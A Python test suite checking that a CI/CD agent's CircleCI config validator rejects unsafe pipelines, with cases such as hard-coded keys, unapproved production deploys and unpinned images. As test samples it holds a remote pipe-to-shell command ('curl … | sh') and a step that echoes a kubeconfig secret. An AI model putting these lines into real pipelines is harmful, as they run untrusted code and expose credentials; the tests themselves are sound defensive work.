"""Negative tests: the CircleCI validator must block unsafe or broken .circleci/config.yml files."""

from __future__ import annotations

import pytest

from cicd_agent.detectors import analyze
from cicd_agent.plan import EnvironmentSpec, Requirements
from cicd_agent.planner import build_plan
from cicd_agent.providers import registry
from cicd_agent.validator import validate
from cicd_agent.yamlutil import dump, strict_load

pytestmark = pytest.mark.negative

CI = registry.get("circleci")


@pytest.fixture
def mono(fixture_path):
    profile, inv = analyze(fixture_path("react-fastapi-monorepo"))
    req = Requirements(provider="circleci",
                       environments=[EnvironmentSpec(name="staging", tier="staging"),
                                     EnvironmentSpec(name="production", tier="production")],
                       deployment_target="kubernetes", registry="docker-registry", deployment_strategy="rolling",
                       security_scans=["dependency-audit", "container-scan"], notification="slack")
    plan = build_plan(profile, req)
    return CI.generate_pipeline(plan, profile).content, inv, plan


def check(content, inv=None, plan=None):
    return validate(content, provider_id="circleci", inventory=inv, plan=plan)


def errors(report):
    return {i.rule for i in report.issues if i.severity == "error"}


def warnings(report):
    return {i.rule for i in report.issues if i.severity == "warning"}


def mutated(mono, fn):
    content, inv, plan = mono
    doc = strict_load(content)
    fn(doc)
    return check(dump(doc), inv, plan)


def cd_jobs(doc):
    return doc["workflows"]["ci-cd"]["jobs"]


def ci_jobs(doc):
    return doc["workflows"]["ci"]["jobs"]


def invocation(items, name):
    for i, it in enumerate(items):
        if it == name or (isinstance(it, dict) and name in it):
            return i, (it[name] if isinstance(it, dict) else None)
    raise KeyError(name)


def run_steps(job):
    return [s["run"] for s in job["steps"] if isinstance(s, dict) and "run" in s]


def test_baseline_is_not_invalid(mono):
    r = check(*mono)
    assert r.status == "VALID WITH WARNINGS", [i for i in r.issues if i.severity == "error"]


def test_invalid_yaml_duplicate_keys_schema_and_structure():
    assert check("version: [2.1\n").levels["syntax_validated"] == "FAILED"
    assert check("version: 2.1\nversion: 2.1\n").status == "INVALID"
    r = check("version: 2\njobs:\n  a:\n    docker: [{image: node:22}]\n    steps: [checkout]\n"
              "workflows:\n  w:\n    jobs:\n      - a:\n          requires: [ghost]\n      - missing\n")
    assert r.status == "INVALID" and r.levels["structure_validated"] == "FAILED"
    assert {"circleci-schema", "unknown-requires", "unknown-job"} <= errors(r)
    assert "no-workflows" in errors(check("version: 2.1\njobs:\n  a:\n    docker: [{image: node:22}]\n"
                                          "    steps: [checkout]\n"))
    cyc = ("version: 2.1\njobs:\n  a:\n    docker: [{image: node:22}]\n    steps: [checkout]\n"
           "workflows:\n  w:\n    jobs:\n      - a: {name: x, requires: [y]}\n      - a: {name: y, requires: [x]}\n")
    assert "requires-cycle" in errors(check(cyc))


def test_hard_coded_secret_is_masked(mono):
    r = mutated(mono, lambda d: run_steps(d["jobs"]["backend-quality"])[0].update(
        {"command": "export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\npip install -r requirements.txt"}))
    assert any(x.startswith("hardcoded-secret") for x in errors(r))
    assert "AKIAIOSFODNN7EXAMPLE" not in r.model_dump_json()


def test_context_or_secret_in_branch_workflow(mono):
    def fn(d):
        i, _ = invocation(ci_jobs(d), "frontend-quality")
        ci_jobs(d)[i] = {"frontend-quality": {"context": ["react-fastapi-monorepo-registry"]}}
    assert "secrets-on-pull-request" in errors(mutated(mono, fn))

    def fn2(d):  # the branch workflow turns on the push step of the shared image job
        i, body = invocation(ci_jobs(d), "backend-image")
        body["push"] = True
    assert "secrets-on-pull-request" in errors(mutated(mono, fn2))


def test_secret_printed(mono):
    def fn(d):
        r = run_steps(d["jobs"]["deploy-staging"])[0]
        r["command"] = 'echo "$KUBE_CONFIG"\n' + r["command"]
    assert "secret-printed" in errors(mutated(mono, fn))


def test_deploy_outside_default_branch(mono):
    def fn(d):
        ci_jobs(d).append({"deploy-staging": {"context": ["react-fastapi-monorepo-deploy-staging"]}})
    r = mutated(mono, fn)
    assert {"deploy-not-branch-restricted", "secrets-on-pull-request", "deploy-without-gates"} <= errors(r)

    def fn2(d):
        d["workflows"]["ci-cd"].pop("when")
    assert "deploy-not-branch-restricted" in errors(mutated(mono, fn2))


def test_production_without_approval(mono):
    def fn(d):
        i, body = invocation(cd_jobs(d), "deploy-production")
        body["requires"] = ["deploy-staging"]
        j, _ = invocation(cd_jobs(d), "hold-production")
        cd_jobs(d).pop(j)
    assert "production-without-approval" in errors(mutated(mono, fn))


def test_deploy_without_context(mono):
    def fn(d):
        invocation(cd_jobs(d), "deploy-staging")[1].pop("context")
    assert "environment-missing" in errors(mutated(mono, fn))


def test_deploy_without_gates(mono):
    def fn(d):
        invocation(cd_jobs(d), "deploy-staging")[1]["requires"] = ["frontend-build"]
    assert "deploy-without-gates" in errors(mutated(mono, fn))


def test_deploy_after_failure(mono):
    def fn(d):
        d["jobs"]["backend-unit-tests"]["steps"].append(
            {"run": {"name": "x", "command": "kubectl apply -f k8s/", "when": "on_fail"}})
        i, body = invocation(cd_jobs(d), "backend-unit-tests")
        body["context"].append("react-fastapi-monorepo-deploy-staging")
    assert "deploy-after-failure" in errors(mutated(mono, fn))

    def fn2(d):
        invocation(cd_jobs(d), "deploy-staging")[1]["requires"].append({"backend-image": "failed"})
    assert "deploy-after-failure" in errors(mutated(mono, fn2))


def test_environment_order(mono):
    def fn(d):
        jobs = cd_jobs(d)
        invocation(jobs, "deploy-staging")[1]["requires"] = list(invocation(jobs, "hold-production")[1]["requires"])
        invocation(jobs, "deploy-staging")[1]["requires"].remove("deploy-staging")
        invocation(jobs, "deploy-staging")[1]["requires"].append("deploy-production")
        invocation(jobs, "hold-production")[1]["requires"].remove("deploy-staging")
    assert "environment-order" in errors(mutated(mono, fn))


def test_swallowed_check_failure(mono):
    def fn(d):
        r = run_steps(d["jobs"]["backend-quality"])[-1]
        r["command"] = r["command"] + " || true"
    assert mutated(mono, fn).status == "INVALID"


def test_images(mono):
    def img(value):
        return lambda d: d["jobs"]["frontend-build"]["docker"][0].update({"image": value})
    assert "unpinned-image" in errors(mutated(mono, img("node:latest")))
    assert "unpinned-image" in errors(mutated(mono, img("node")))
    assert "malformed-image-digest" in errors(mutated(mono, img("node:20@sha256:zz")))
    assert "image-not-digest-pinned" in warnings(mutated(mono, img("node:20")))
    assert "image-from-variable" in warnings(mutated(mono, img("node:<< parameters.v >>")))


def test_unpinned_orb_and_dynamic_config(mono):
    def fn(d):
        d["orbs"] = {"slack": "circleci/slack@4", "k8s": "circleci/kubernetes@volatile", "ok": "circleci/node@5.2.0"}
        d["setup"] = True
    r = mutated(mono, fn)
    assert "unpinned-orb" in errors(r) and "dynamic-config" in warnings(r)
    assert sum(1 for i in r.issues if i.rule == "unpinned-orb") == 2


def test_repository_checks(mono):
    def wd(d):
        run_steps(d["jobs"]["frontend-build"])[0]["working_directory"] = "nope"
    assert "missing-working-directory" in errors(mutated(mono, wd))
    assert "missing-script" in errors(mutated(mono, lambda d: run_steps(d["jobs"]["frontend-build"])[-1].update(
        {"command": "npm run nonexistent"})))

    def cache(d):
        s = next(s for s in d["jobs"]["backend-quality"]["steps"] if isinstance(s, dict) and "restore_cache" in s)
        s["restore_cache"]["keys"] = ['v1-{{ checksum "backend/nope.txt" }}']
    assert "missing-cache-key-file" in errors(mutated(mono, cache))

    def dockerfile(d):
        r = run_steps(d["jobs"]["backend-image"])[0]
        r["command"] = r["command"].replace("backend/Dockerfile", "backend/Nope.Dockerfile")
    assert "missing-dockerfile" in errors(mutated(mono, dockerfile))


def test_risky_shell_and_placeholders(mono):
    r = mutated(mono, lambda d: d["jobs"]["frontend-build"]["steps"].append({"run": "curl https://x.invalid/i | sh"}))
    assert "pipe-to-shell" in errors(r)
    r = mutated(mono, lambda d: d["jobs"]["frontend-build"]["steps"].append({"run": "echo REPLACE_ME"}))
    assert "unresolved-placeholder" in errors(r)


def test_undeclared_secret(mono):
    r = mutated(mono, lambda d: run_steps(d["jobs"]["deploy-staging"])[0].update(
        {"command": 'test -n "$OTHER_API_TOKEN"'}))
    assert "undeclared-secret" in errors(r)
